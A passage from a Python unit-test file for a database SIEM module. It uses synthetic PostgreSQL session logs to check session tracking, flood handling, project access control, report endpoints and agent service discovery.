            self.assertEqual(db.record_db_audit_sessions(78, seed_events), 4)
            self.assertEqual(db.record_db_audit_sessions(78, burst_events), 110)

            res = asyncio.run(app_module.api_get_server_db_sessions(78, limit=100))
            sessions = res["sessions"]
            self.assertEqual(len(sessions), 100)
            pg_rows = [s for s in sessions if s["db_user"] == "postgres"]
            self.assertEqual(len(pg_rows), 1, "Human postgres login must NOT be buried by mdm_deployment@10.0.0.27")
            self.assertEqual(pg_rows[0]["status"], "closed")
            self.assertEqual(pg_rows[0]["duration_seconds"], 120)
            self.assertIsNotNone(pg_rows[0].get("logout_time"))

            nav_rows = [s for s in sessions if s["db_user"] == "appuser"]
            self.assertEqual(len(nav_rows), 1, "Direct Navicat login must NOT be buried by mdm_deployment")
            self.assertEqual(nav_rows[0]["client_ip"], "192.168.10.50")

            # Verify fallback close does NOT hijack an unrelated open session with mismatched duration (10:54:10 vs 10:54:11 + 62s)
            mismatch_evs = [
                {
                    "db_engine": "postgresql", "instance_id": "postgresql:6412:data:abc123", "port": 6412, "pid": 8801,
                    "timestamp": "2026-12-18 10:54:10.000 IST", "level": "LOG", "category": "PG_CONNECTION",
                    "excerpt": "[2026-12-18 10:54:10.000 IST]mdm_deployment@10.0.0.20->meter:[unknown] [8801] LOG:  connection authorized: user=mdm_deployment database=meterdata_gescom",
                },
                {
                    "db_engine": "postgresql", "instance_id": "postgresql:6412:data:abc123", "port": 6412, "pid": 8802,
                    "timestamp": "2026-12-18 10:54:11.000 IST", "level": "LOG", "category": "PG_CONNECTION",
                    "excerpt": "[2026-12-18 10:54:11.000 IST]mdm_deployment@10.0.0.20->meter:app [8802] LOG:  disconnection: session time: 0:01:02.000 user=mdm_deployment database=meterdata_gescom host=10.0.0.20",
                },
            ]
            self.assertEqual(db.record_db_audit_sessions(78, mismatch_evs), 2)
            with db.get_db_connection() as conn:
                with conn.cursor() as cur:
                    cur.execute("SELECT status, logout_time FROM db_audit_sessions WHERE server_id = %s AND pid = 8801;", (78,))
                    r8801 = cur.fetchone()
                    self.assertEqual(r8801["status"], "active", "62s close from pid 8802 must NOT hijack 1s-old pid 8801 open")
                    cur.execute("SELECT login_time, logout_time, duration_seconds FROM db_audit_sessions WHERE server_id = %s AND pid = 8802;", (78,))
                    r8802 = cur.fetchone()
                    self.assertEqual(r8802["duration_seconds"], 62)

            # Even 105 mid-flight ACTIVE mdm_deployment@10.0.0.27 rows must NOT push postgres or Navicat out of LIMIT 100
            active_flood = [
                {
                    "db_engine": "postgresql", "instance_id": "postgresql:6412:data:abc123", "port": 6412, "pid": 9100 + j,
                    "timestamp": f"2026-12-18 11:52:{j % 60:02d}.{j:03d} IST", "level": "LOG", "category": "PG_CONNECTION",
                    "excerpt": f"[2026-12-18 11:52:{j % 60:02d}.{j:03d} IST]mdm_deployment@10.0.0.27->meter:[unknown] [{9100+j}] LOG:  connection authorized: user=mdm_deployment database=meterdata_bescom",
                }
                for j in range(105)
            ]
            self.assertEqual(db.record_db_audit_sessions(78, active_flood), 105)
            res2 = asyncio.run(app_module.api_get_server_db_sessions(78, limit=100))
            self.assertTrue(any(s["db_user"] == "postgres" for s in res2["sessions"]))
            self.assertTrue(any(s["db_user"] == "appuser" for s in res2["sessions"]))

            # Orphaned 18:05 mdm_deployment@10.0.0.27 active row (pid 5001) must have been auto-closed by stale pool reconciliation
            with db.get_db_connection() as conn:
                with conn.cursor() as cur:
                    cur.execute("SELECT status FROM db_audit_sessions WHERE server_id = %s AND pid = 5001;", (78,))
                    row5001 = cur.fetchone()
                    self.assertEqual(row5001["status"], "closed")

            # Verify Group C user-based filter & live autocomplete distinct_users facet
            filtered_res = asyncio.run(app_module.api_get_server_db_sessions(78, limit=100, db_user="mdm_deployment"))
            self.assertGreater(len(filtered_res["sessions"]), 0)
            self.assertTrue(all(s["db_user"] == "mdm_deployment" for s in filtered_res["sessions"]))
            dist_names = [u["db_user"] for u in filtered_res["distinct_users"]]
            self.assertIn("mdm_deployment", dist_names)
            self.assertIn("postgres", dist_names)
            self.assertIn("appuser", dist_names)

    def test_db_siem_fleet_page_apis_rbac_and_reports(self):
        """Verify Fleet DB SIEM APIs, Group C user suggestions, Reports endpoints, and project RBAC."""
        from tests.test_user_audit import _call_asgi

        with self._sqlite_env():
            with db.get_db_connection() as conn:
                with conn.cursor() as cur:
                    cur.execute("INSERT OR IGNORE INTO projects (id, name) VALUES (1, 'BESCOM_PROD'), (2, 'RESTRICTED_PROJ');")
                    cur.execute("UPDATE servers SET project_id = 1 WHERE id = 78;")
                    cur.execute(
                        "INSERT OR IGNORE INTO servers (id, name, hostname, ip, ip_address, status, project_id, approved_by, is_maintenance) "
                        "VALUES (99, 'OTHER_DB', 'OTHER_DB', '10.0.99.9', '10.0.99.9', 'online', 2, 'admin', 0);"
                    )
                conn.commit()

            db.save_db_instances(78, [
                {
                    "db_engine": "postgresql", "instance_id": "pg:6412:data", "version": "14.24",
                    "port": 6412, "pid": 3963, "user": "postgres", "data_dir": "/data/pgsql/14/data",
                    "log_connections": "on", "log_disconnections": "on", "log_statement": "ddl",
                    "log_collector": "on", "ssl": "off", "password_encryption": "md5",
                    "hba_risks": ["hba_open_cidr"], "audit_ready": True, "readiness_issues": [],
                    "parser_status": "active",
                },
                {
                    "db_engine": "postgresql", "instance_id": "pg:6413:main", "version": "12.1",
                    "port": 6413, "pid": 5214, "user": "postgres", "data_dir": "/data/pgsql/14/main",
                    "log_connections": "off", "log_disconnections": "off", "log_statement": "none",
                    "log_collector": "on", "ssl": "off", "password_encryption": "md5",
                    "hba_risks": [], "audit_ready": False,
                    "readiness_issues": ["log_connections is off", "log_disconnections is off"],
                    "parser_status": "standby",
                },
            ])
            db.record_db_audit_sessions(78, [
                {
                    "db_engine": "postgresql", "instance_id": "pg:6412:data", "port": 6412, "pid": 1101,
                    "timestamp": "2026-12-18 09:00:00 IST", "level": "LOG", "category": "PG_CONNECTION",
                    "excerpt": "[2026-12-18 09:00:00 IST]postgres@[local]->postgres:psql [1101] LOG:  connection authorized: user=postgres database=postgres application_name=psql",
                },
                {
                    "db_engine": "postgresql", "instance_id": "pg:6412:data", "port": 6412, "pid": 1102,
                    "timestamp": "2026-12-18 09:01:00 IST", "level": "LOG", "category": "PG_CONNECTION",
                    "excerpt": "[2026-12-18 09:01:00 IST]svc_app@10.0.0.27->prod:app [1102] LOG:  disconnection: session time: 0:00:10.000 user=svc_app database=prod host=10.0.0.27",
                },
            ])
            db.record_db_audit_sessions(99, [
                {
                    "db_engine": "postgresql", "instance_id": "pg:5432:main", "port": 5432, "pid": 2201,
                    "timestamp": "2026-12-18 09:05:00 IST", "level": "LOG", "category": "PG_CONNECTION",
                    "excerpt": "[2026-12-18 09:05:00 IST]secret_user@10.0.99.2->secret:psql [2201] LOG:  connection authorized: user=secret_user database=secret application_name=psql",
                },
            ])
            with db.get_db_connection() as conn:
                with conn.cursor() as cur:
                    cur.execute(
                        """INSERT INTO incidents (server_id, title, description, severity, status, occurrences, is_read, evidence_data, dedup_key)
                           VALUES (78, 'Insecure PostgreSQL pg_hba.conf — Port 6412', 'Open trust rule', 'high', 'open', 1, 0, %s, '78:PG_HBA_RISK:6412');""",
                        (json.dumps({"source": "db_siem", "port": 6412, "rule_id": "PG_HBA_RISK"}),),
                    )
                conn.commit()

            admin_user = {"id": 1, "username": "admin", "role": "admin"}
            p1_user = {"id": 2, "username": "bescom_ops", "role": "normal"}

            with patch.object(app_module, "get_session_user", return_value=admin_user), \
                 patch.object(app_module, "is_admin_user", return_value=True):
                r_page = _call_asgi(app_module.app, "GET", "/db-siem")
                self.assertEqual(r_page.status_code, 200)
                self.assertIn("DATABASE SIEM", r_page.text)

                r_ov = _call_asgi(app_module.app, "GET", "/api/db-siem/overview")
                self.assertEqual(r_ov.status_code, 200)
                ov = r_ov.json()
                self.assertEqual(ov["summary"]["total_clusters"], 2)
                self.assertEqual(ov["summary"]["needs_audit_config"], 1)
                self.assertEqual(ov["summary"]["hba_risk_clusters"], 1)
                self.assertEqual(ov["summary"]["open_alerts"], 1)

                r_al = _call_asgi(app_module.app, "GET", "/api/db-siem/alerts?port=6412")
                self.assertEqual(r_al.status_code, 200)
                self.assertEqual(r_al.json()["total"], 1)

                r_sess = _call_asgi(app_module.app, "GET", "/api/db-siem/sessions?server_id=78&timeframe=all")
                self.assertEqual(r_sess.status_code, 200)
                sj = r_sess.json()
                self.assertEqual(len(sj["unconfigured_clusters"]), 1)
                self.assertEqual(sj["unconfigured_clusters"][0]["port"], 6413)
                self.assertIn("postgres", [u["db_user"] for u in sj["distinct_users"]])

                # Reports APIs (DB SIEM + Group C Sessions)
                r_rep_siem = _call_asgi(app_module.app, "GET", "/api/reports/db-siem/data?server_id=78&port=6412&timeframe=30d")
                self.assertEqual(r_rep_siem.status_code, 200)
                self.assertEqual(r_rep_siem.json()["summary"]["cluster_count"], 1)
                self.assertEqual(r_rep_siem.json()["instances"][0]["port"], 6412)

                r_rep_csv = _call_asgi(app_module.app, "GET", "/api/reports/db-siem/export-csv?server_id=78&port=6412&timeframe=30d")
                self.assertEqual(r_rep_csv.status_code, 200)
                self.assertIn("Database SIEM Security & Posture Report", r_rep_csv.text)

                r_rep_usr = _call_asgi(app_module.app, "GET", "/api/reports/db-sessions/users?server_id=78")
                self.assertEqual(r_rep_usr.status_code, 200)
                self.assertIn("svc_app", [u["db_user"] for u in r_rep_usr.json()["users"]])

                r_rep_sess = _call_asgi(app_module.app, "GET", "/api/reports/db-sessions/data?server_id=78&db_user=svc_app&timeframe=30d")
                self.assertEqual(r_rep_sess.status_code, 200)
                self.assertEqual(len(r_rep_sess.json()["sessions"]), 1)
                self.assertEqual(r_rep_sess.json()["sessions"][0]["db_user"], "svc_app")

            # Enforce strict project RBAC: normal user assigned ONLY project 1 must be blocked from project 2 / server 99
            with patch.object(app_module, "get_session_user", return_value=p1_user), \
                 patch.object(app_module, "is_admin_user", return_value=False), \
                 patch.object(app_module, "get_authorized_project_ids", return_value=[1]):
                r_forbidden = _call_asgi(app_module.app, "GET", "/api/db-siem/sessions?server_id=99&timeframe=all")
                self.assertEqual(r_forbidden.status_code, 403)
                r_allowed = _call_asgi(app_module.app, "GET", "/api/db-siem/sessions?timeframe=all")
                self.assertEqual(r_allowed.status_code, 200)
                allowed_users = [s["db_user"] for s in r_allowed.json()["sessions"]]
                self.assertNotIn("secret_user", allowed_users)
                self.assertIn("postgres", allowed_users)

            # Verify sidebar order (DATABASE SIEM before VULNERABILITIES) + Reports/DB SIEM clear controls
            root_dir = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
            with open(os.path.join(root_dir, "templates", "base.html"), "r", encoding="utf-8") as f:
                base_html = f.read()
            self.assertLess(base_html.index('data-nav="db-siem"'), base_html.index('data-nav="vulnerabilities"'))
            with open(os.path.join(root_dir, "templates", "reports.html"), "r", encoding="utf-8") as f:
                rep_html = f.read()
            for tok in ("db-siem-report-form", "db-siem-report-port", "db-sess-report-form", "db-sess-report-user-search", "db-sess-report-user-clear"):
                self.assertIn(tok, rep_html)
            with open(os.path.join(root_dir, "templates", "db_siem.html"), "r", encoding="utf-8") as f:
                dbs_html = f.read()
            for tok in ("dbsClearSessionFilters", "dbs-sess-clear-btn", "dbs-sess-active-filters", "dbs-ip-clear", "dbs-sess-show-auto"):
                self.assertIn(tok, dbs_html)

            # Orphan 'local' mdm_deployment active row must reconcile to 'closed' when newer short closed pool rows have host IP 10.0.0.27 (<=120s)
            orphan_evs = [
                {
                    "db_engine": "postgresql", "instance_id": "pg:6412:data", "port": 6412, "pid": 9901,
                    "timestamp": "2026-12-18 11:50:00.000 IST", "level": "LOG", "category": "PG_CONNECTION",
                    "excerpt": "[2026-12-18 11:50:00.000 IST]mdm_deployment@[local]->prod:[unknown] [9901] LOG:  connection authorized: user=mdm_deployment database=meterdata_bescom",
                },
                {
                    "db_engine": "postgresql", "instance_id": "pg:6412:data", "port": 6412, "pid": 9902,
                    "timestamp": "2026-12-18 11:55:00.000 IST", "level": "LOG", "category": "PG_CONNECTION",
                    "excerpt": "[2026-12-18 11:55:00.000 IST]mdm_deployment@10.0.0.27->prod:app [9902] LOG:  disconnection: session time: 0:01:02.000 user=mdm_deployment database=meterdata_bescom host=10.0.0.27",
                },
            ]
            db.record_db_audit_sessions(78, orphan_evs)
            with db.get_db_connection() as conn:
                with conn.cursor() as cur:
                    cur.execute("SELECT status FROM db_audit_sessions WHERE server_id = %s AND pid = 9901;", (78,))
                    self.assertEqual(cur.fetchone()["status"], "closed", "Orphan local pool active row should reconcile against mdm_deployment@10.0.0.27 closed rows")

            # Flood regression (>5000 automated mdm_deployment rows): overview KPI MUST count beyond 5000 AND human users stay visible
            now_utc = db.datetime.now(db.timezone.utc)
            recent_iso = now_utc.strftime("%Y-%m-%d %H:%M:%S")
            with db.get_db_connection() as conn:
                with conn.cursor() as cur:
                    flood_params = [
                        (78, "postgresql", "pg:6412:data", 6412, "mdm_deployment", "meterdata_bescom", "10.0.0.27",
                         40000 + idx, "md5", recent_iso, recent_iso, 29, "closed", "flood")
                        for idx in range(5150)
                    ]
                    raw_sq = getattr(conn, "conn", None)
                    if raw_sq is not None:
                        raw_sq.executemany(
                            """INSERT INTO db_audit_sessions
                               (server_id, db_engine, instance_id, port, db_user, db_name, client_ip, pid, auth_method, login_time, logout_time, duration_seconds, status, raw_excerpt)
                               VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?);""",
                            flood_params,
                        )
                    else:
                        for row_p in flood_params:
                            cur.execute(
                                """INSERT INTO db_audit_sessions
                                   (server_id, db_engine, instance_id, port, db_user, db_name, client_ip, pid, auth_method, login_time, logout_time, duration_seconds, status, raw_excerpt)
                                   VALUES (%s, %s, %s, %s, %s, %s, %s, %s, %s, %s, %s, %s, %s, %s);""",
                                row_p,
                            )
                conn.commit()

            with patch.object(app_module, "get_session_user", return_value=admin_user), \
                 patch.object(app_module, "is_admin_user", return_value=True):
                r_ov_big = _call_asgi(app_module.app, "GET", "/api/db-siem/overview")
                self.assertEqual(r_ov_big.status_code, 200)
                ov_sum = r_ov_big.json()["summary"]
                self.assertGreaterEqual(ov_sum["total_sessions_24h"], 5150, f"Overview KPI must NOT cap at 5000: {ov_sum}")
                self.assertGreaterEqual(ov_sum["automated_sessions_24h"], 5150)

                r_flood_sess = _call_asgi(app_module.app, "GET", "/api/db-siem/sessions?server_id=78&timeframe=all&include_automated=false")
                self.assertEqual(r_flood_sess.status_code, 200)
                fsj = r_flood_sess.json()
                self.assertIn("postgres", [u["db_user"] for u in fsj["distinct_users"]], "postgres vanished from distinct_users behind 5150 pool rows")
                self.assertIn("postgres", [s["db_user"] for s in fsj["sessions"]], "postgres vanished from Focus View behind 5150 pool rows")

                r_flood_users = _call_asgi(app_module.app, "GET", "/api/reports/db-sessions/users?server_id=78&timeframe=30d")
                self.assertEqual(r_flood_users.status_code, 200)
                self.assertIn("postgres", [u["db_user"] for u in r_flood_users.json()["users"]], "postgres vanished from Reports user suggestions behind 5150 pool rows")

                r_flood_pick = _call_asgi(app_module.app, "GET", "/api/db-siem/sessions?server_id=78&db_user=postgres&timeframe=all")
                self.assertEqual(r_flood_pick.status_code, 200)
                self.assertGreaterEqual(len(r_flood_pick.json()["sessions"]), 1)
                self.assertTrue(all(s["db_user"] == "postgres" for s in r_flood_pick.json()["sessions"]))

    def test_db_sessions_priority_ingest_window_facets_and_historical_dba_hints(self):
        """Verify >800 event batches preserve priority=1 postgres logins, facets match timeframe, and older DBA logins surface."""
        from datetime import datetime, timedelta, timezone
        from tests.test_user_audit import _call_asgi

        with self._sqlite_env():
            with db.get_db_connection() as conn:
                with conn.cursor() as cur:
                    cur.execute(
                        "INSERT OR IGNORE INTO servers (id, name, hostname, ip, ip_address, status, approved_by) "
                        "VALUES (79, 'db-79', 'db-node-79', '10.0.0.79', '10.0.0.79', 'online', 'admin');"
                    )
                    conn.commit()

            now_utc = datetime.now(timezone.utc)
            batch_logs = []
            for idx in range(850):
                t_str = (now_utc - timedelta(minutes=2) + timedelta(milliseconds=idx * 10)).strftime("%Y-%m-%d %H:%M:%S.%f")[:-3] + " UTC"
                batch_logs.append({
                    "db_engine": "postgresql",
                    "instance_id": "pg-6412",
                    "port": 6412,
                    "timestamp": t_str,
                    "pid": 20000 + idx,
                    "level": "LOG",
                    "category": "PG_CONNECTION",
                    "priority": 2,
                    "excerpt": "connection authorized: user=mdm_deployment database=mdmdb host=10.0.0.27",
                })
            batch_logs.append({
                "db_engine": "postgresql",
                "instance_id": "pg-6412",
                "port": 6412,
                "timestamp": (now_utc - timedelta(minutes=1)).strftime("%Y-%m-%d %H:%M:%S.100 UTC"),
                "pid": 99001,
                "level": "LOG",
                "category": "PG_CONNECTION",
                "priority": 1,
                "excerpt": "connection authorized: user=postgres database=postgres application_name=psql",
            })
            db.record_db_audit_sessions(79, batch_logs)

            with db.get_db_connection() as conn:
                with conn.cursor() as cur:
                    cur.execute("SELECT db_user, status FROM db_audit_sessions WHERE server_id = 79 AND db_user = 'postgres';")
                    pg_rows = cur.fetchall()
                    self.assertEqual(len(pg_rows), 1, "priority=1 postgres login was truncated out of >800 batch")

                    four_days_ago = (now_utc - timedelta(days=4)).strftime("%Y-%m-%d %H:%M:%S")
                    three_days_ago = (now_utc - timedelta(days=3)).strftime("%Y-%m-%d %H:%M:%S")
                    cur.execute("UPDATE db_audit_sessions SET login_time = %s WHERE server_id = 79 AND db_user = 'postgres';", (four_days_ago,))
                    cur.execute(
                        "UPDATE db_audit_sessions SET login_time = %s WHERE id IN (SELECT id FROM db_audit_sessions WHERE server_id = 79 AND db_user = 'mdm_deployment' ORDER BY id ASC LIMIT 200);",
                        (three_days_ago,),
                    )
                    conn.commit()

            admin_user = {"id": 1, "username": "admin", "role": "admin"}
            with patch.object(app_module, "get_session_user", return_value=admin_user), \
                 patch.object(app_module, "is_admin_user", return_value=True):
                r_24h = _call_asgi(app_module.app, "GET", "/api/db-siem/sessions?server_id=79&timeframe=24h&include_automated=false")
                self.assertEqual(r_24h.status_code, 200)
                j24 = r_24h.json()
                mdm_24 = [u for u in j24["distinct_users"] if u["db_user"] == "mdm_deployment"]
                self.assertTrue(mdm_24, "mdm_deployment missing from 24h facets")
                self.assertLess(mdm_24[0]["session_count"], 799, "distinct_users mixed all-time count into Last 24 Hours")
                self.assertNotIn("postgres", [u["db_user"] for u in j24["distinct_users"]])
                self.assertIn("postgres", [u["db_user"] for u in j24["historical_dba_users"]], "4-day-old postgres login missing from historical_dba_users hint")

                r_7d = _call_asgi(app_module.app, "GET", "/api/db-siem/sessions?server_id=79&timeframe=7d&include_automated=false")
                self.assertEqual(r_7d.status_code, 200)
                j7 = r_7d.json()
                self.assertIn("postgres", [u["db_user"] for u in j7["distinct_users"]])
                self.assertIn("postgres", [s["db_user"] for s in j7["sessions"]])
                self.assertEqual(j7["historical_dba_users"], [])

    def test_agent_discover_services_ignores_pg_workers_and_bounds_cache(self):
        """Ensure PostgreSQL backend worker processes never accumulate in known_services or DB JSON."""
        agent_extracted.known_services.clear()
        agent_extracted._stopped_service_since.clear()
        agent_extracted.last_service_discovery = 0

        master_line = "3963657 postgres 12000 0.0 0.2 /usr/lib/postgresql/14/bin/postgres -D /data/pgsql/14/data -p 6412"
        worker_lines = [
            f"{310000 + i} postgres 15 0.1 0.1 postgres: 14/data: mdm_deployment meterdata_gescom 10.0.0.27({40000 + i}) idle"
            for i in range(150)
        ] + [
            "310999 postgres 500 0.0 0.0 postgres: checkpointer",
            "311000 postgres 5 0.0 0.0 psql -p 6412 -c \\q",
        ]
        ps_payload = ("\n".join([master_line] + worker_lines)).encode("utf-8")

        def _fake_subproc(cmd, *args, **kwargs):
            if cmd and cmd[0] == "systemctl":
                return b""
            if cmd and cmd[0] == "ps":
                return ps_payload
            if cmd and cmd[0] == "docker":
                raise FileNotFoundError("no docker")
            return b""

        with patch.object(agent_extracted, "get_open_ports", return_value=[{"pid": 3963657, "port": 6412}]), \
             patch.object(agent_extracted.subprocess, "check_output", side_effect=_fake_subproc):
            svcs = agent_extracted.discover_services(force=True)

        self.assertEqual(len(svcs), 1, f"Forked postgres workers leaked into known_services: {svcs}")
        self.assertEqual(svcs[0]["id"], "proc:postgresql-postgresql")
        self.assertEqual(svcs[0]["pid"], 3963657)

        # Transient standalone app stops and must be evicted after 120s instead of leaking forever
        agent_extracted.known_services["proc:python-app-temp.py"] = {
            "id": "proc:python-app-temp.py", "name": "temp.py", "type": "Python app",
            "managed_by": "process", "status": "running", "pid": 44444,
        }
        with patch.object(agent_extracted, "get_open_ports", return_value=[{"pid": 3963657, "port": 6412}]), \
             patch.object(agent_extracted.subprocess, "check_output", side_effect=_fake_subproc), \
             patch.object(agent_extracted.time, "time", return_value=1000.0):
            agent_extracted.discover_services(force=True)
        self.assertIn("proc:python-app-temp.py", agent_extracted.known_services)
        with patch.object(agent_extracted, "get_open_ports", return_value=[{"pid": 3963657, "port": 6412}]), \
             patch.object(agent_extracted.subprocess, "check_output", side_effect=_fake_subproc), \
             patch.object(agent_extracted.time, "time", return_value=1125.0):
            agent_extracted.discover_services(force=True)
        self.assertNotIn("proc:python-app-temp.py", agent_extracted.known_services)

        # Existing DB JSON with bloated worker entries must be sanitized cleanly
        cleaned = db.sanitize_services_list([
            svcs[0],
            {"id": "proc:postgresql-postgresql-313479", "name": "PostgreSQL", "managed_by": "process", "status": "stopped", "ports": [], "cmdline": "postgres: 14/data: mdm_deployment idle"},
        ])
        self.assertEqual([c["id"] for c in cleaned], ["proc:postgresql-postgresql"])

    def test_big_prod_db_closes_beat_opens_and_pids_above_512_tracked(self):
        """On large Prod DBs (>512 live PIDs, >150 events/cycle), tracked closes (p=2) and DBA logins (p=1) beat pool opens (p=3)."""
        with tempfile.TemporaryDirectory() as td:
            agent_extracted._db_rate_counters.clear()
            agent_extracted._db_active_conn_pids.clear()
            log_f = os.path.join(td, "postgresql-Prod.log")
            with open(log_f, "w", encoding="utf-8") as f:
                f.write("")
            inst = {"instance_id": "pg:6412:prod", "port": 6412, "db_engine": "postgresql", "active_log_file": log_f}
            chk = {"path": log_f, "inode": os.stat(log_f).st_ino, "device": os.stat(log_f).st_dev, "offset": 0}
            # Open 650 concurrent pool PIDs across batches so _db_active_conn_pids must hold >512 entries
            for b_idx in range(7):
                agent_extracted._db_rate_counters.clear()
                with open(log_f, "a", encoding="utf-8") as f:
                    for k in range(95):
                        pid_v = 10000 + b_idx * 100 + k
                        f.write(f"[2026-12-21 16:40:{k%60:02d}.000 IST]mdm_deployment@10.0.0.27->prod:[unknown] [{pid_v}] LOG:  connection authorized: user=mdm_deployment database=prod\n")
                res = agent_extracted._tail_pg_instance_log(inst, chk, 524288)
                evts, _, chk = res
                chk = chk
            self.assertGreaterEqual(len(agent_extracted._db_active_conn_pids), 650, "Big Prod DB cap must hold >512 active PIDs")

            # Now write 90 new pool opens + 90 closes (180 > 150) + 1 postgres login; DBA + closes must beat opens
            agent_extracted._db_rate_counters.clear()
            with open(log_f, "a", encoding="utf-8") as f:
                for k in range(90):
                    f.write(f"[2026-12-21 16:42:{k%60:02d}.000 IST]mdm_deployment@10.0.0.27->prod:[unknown] [{30000+k}] LOG:  connection authorized: user=mdm_deployment database=prod\n")
                for k in range(90):
                    pid_close = 10000 + k
                    f.write(f"[2026-12-21 16:42:{k%60:02d}.500 IST]mdm_deployment@10.0.0.27->prod:app [{pid_close}] LOG:  disconnection: session time: 0:02:00.000 user=mdm_deployment database=prod host=10.0.0.27\n")
                f.write("[2026-12-21 16:42:59.900 IST]postgres@[local]->postgres:[unknown] [99111] LOG:  connection authorized: user=postgres database=postgres application_name=psql\n")

            with patch.object(agent_extracted, "_discover_db_instances_readonly", return_value=[inst]), \
                 patch.object(agent_extracted, "load_db_checkpoint", return_value={"instances": {"pg:6412:prod": chk}}):
                telem = agent_extracted.collect_db_siem_telemetry(force_discovery=False)
            out = telem["db_logs"]
            self.assertEqual(len(out), agent_extracted.DB_MAX_EVENTS_PER_CYCLE)
            self.assertEqual(sum(1 for e in out if "user=postgres" in e["excerpt"]), 1)
            self.assertEqual(sum(1 for e in out if "disconnection:" in e["excerpt"] and e["priority"] == 2), 90)
            self.assertTrue(all(e["priority"] == 3 for e in out if "connection authorized:" in e["excerpt"] and "mdm_deployment" in e["excerpt"]))


if __name__ == "__main__":
    unittest.main()
